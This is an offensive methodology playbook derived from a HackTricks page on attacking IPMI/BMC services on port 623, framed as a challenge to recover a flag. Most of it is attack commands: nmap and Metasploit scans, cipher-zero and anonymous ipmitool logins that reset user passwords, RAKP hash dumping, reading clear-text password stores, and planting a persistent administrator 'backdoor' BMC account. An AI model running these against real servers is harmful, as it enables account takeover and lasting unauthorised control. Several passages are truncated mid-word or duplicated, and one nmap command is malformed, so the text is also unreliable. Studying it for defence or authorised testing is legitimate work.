# 623/UDP/TCP - IPMI

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8777895A79FB27BC`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/623-udp-ipmi.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/623-udp-ipmi.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** Unknown
**Difficulty:** 

## Description

Intelligent Platform Management Interface (IPMI) offers a standardized approach for remote management and monitoring of computer systems, independent of the operating system or power state. This technology allows system administrators to manage systems remotely, even when they're off or unresponsive, and is especially useful for: Pre-OS boot configurations Power-off management Recovery from system failures IPMI is capable of monitoring temperatures, voltages, fan speeds, and power supplies, alongside providing inventory information, reviewing hardware logs, and sending alerts via SNMP. Essential for its operation are a power source and a LAN connection. Since its introduction by Intel in 1998, IPMI has been supported by numerous vendors, enhancing remote management capabilities, especially with version 2.0's support for serial over LAN. Key components include: Baseboard Management Contro

## Concept

Supermicro's inclusion of a UPnP SSDP listener in its IPMI firmware, particularly on UDP port 1900, introduces a severe security risk. Vulnerabilities in the Intel SDK for UPnP Devices version 1.3.1, as detailed by Rapid7's disclosure, allow for root access to the BMC:

## Objective

Reproduce the documented solution for 623/UDP/TCP - IPMI and recover the flag.

## Prerequisites

- Install: apt-get install ipmitool # Installation command

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Discovery
- Discovery (command 2)
- IPMI Authentication Bypass via Cipher 0
- IPMI Authentication Bypass via Cipher 0** (command 2)

## Tools

nmap, strings

## Phases

### recon: Discovery

You can identify the version using:

```bash
nmap -n -p 623 10.0.0./24
nmap -n-sU -p 623 10.0.0./24
use  auxiliary/scanner/ipmi/ipmi_version
```

### recon: Discovery (command 2)

You can identify the version using:

```bash
use auxiliary/scanner/ipmi/ipmi_version
nmap -sU --script ipmi-version -p 623 {target_ip}
```

### exploitation: **IPMI Authentication Bypass via Cipher 0**

To detect this flaw, the following Metasploit auxiliary scanner can be employed: Exploitation of this flaw is achievable with ipmitool, as demonstrated below, allowing for the listing and modification of user passwords:

```bash
use auxiliary/scanner/ipmi/ipmi_cipher_zero
```

### exploitation: **IPMI Authentication Bypass via Cipher 0** (command 2)

To detect this flaw, the following Metasploit auxiliary scanner can be employed: Exploitation of this flaw is achievable with ipmitool, as demonstrated below, allowing for the listing and modification of user passwords:

```bash
apt-get install ipmitool # Installation command
ipmitool -I lanplus -C 0 -H {target_ip} -U root -P root user list # Lists users
ipmitool -I lanplus -C 0 -H {target_ip} -U root -P root user set password 2 abc123 # Changes password
```

### analysis: **IPMI 2.0 RAKP Authentication Remote Password Hash Retrieval**

This vulnerability enables retrieval of salted hashed passwords (MD5 and SHA1) for any existing username. To test this vulnerability, Metasploit offers a module:

```bash
msf > use auxiliary/scanner/ipmi/ipmi_dumphashes
```

### analysis: **IPMI Anonymous Authentication**

A default configuration in many BMCs allows "anonymous" access, characterized by null username and password strings. This configuration can be exploited to reset passwords of named user accounts using ipmitool:

```bash
ipmitool -I lanplus -H {target_ip} -U '' -P '' user list
ipmitool -I lanplus -H {target_ip} -U '' -P '' user set password 2 newpassword
```

### analysis: **Supermicro IPMI Clear-text Passwords**

A critical design choice in IPMI 2.0 necessitates the storage of clear-text passwords within BMCs for authentication purposes. Supermicro's storage of these passwords in locations such as /nv/PSBlock or /nv/PSStore raises significant security concerns:

```bash
cat /nv/PSBlock
```

### analysis: **Supermicro IPMI UPnP Vulnerability**

Supermicro's inclusion of a UPnP SSDP listener in its IPMI firmware, particularly on UDP port 1900, introduces a severe security risk. Vulnerabilities in the Intel SDK for UPnP Devices version 1.3.1, as detailed by Rapid7's disclosure, allow for root access to the BMC:

```bash
msf> use exploit/multi/upnp/libupnp_ssdp_overflow
```

### analysis: Introducing Backdoors into BMC from the Host

Upon compromising a host equipped with a BMC, the local BMC interface can be leveraged to insert a backdoor user account, creating a lasting presence on the server. This attack necessitates the presence of ipmitool on the compromised host and the activation of BMC driver support. The following commands illustrate how a new user account can be injected into the BMC using the host's local interface, which bypasses the need for authentication. This technique is applicable to a wide range of operati

```bash
ipmitool user list
ID  Name        Callin  Link Auth    IPMI Msg  Channel Priv Limit
2  ADMIN            true    false      false      Unknown (0x00)
3  root            true    false      false      Unknown (0x00)

ipmitool user set name 4 backdoor
ipmitool user set password 4 backdoor
ipmitool user priv 4 4
ipmitool user list
ID  Name        Callin  Link Auth    IPMI Msg  Channel Priv Limit
2  ADMIN            true    false      false      Unknown (0x00)
3  root            true    false      false      Unknown (0x00)
4  backdoor        true    false      true      ADMINISTRATOR
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/623-udp-ipmi.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/623-udp-ipmi.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
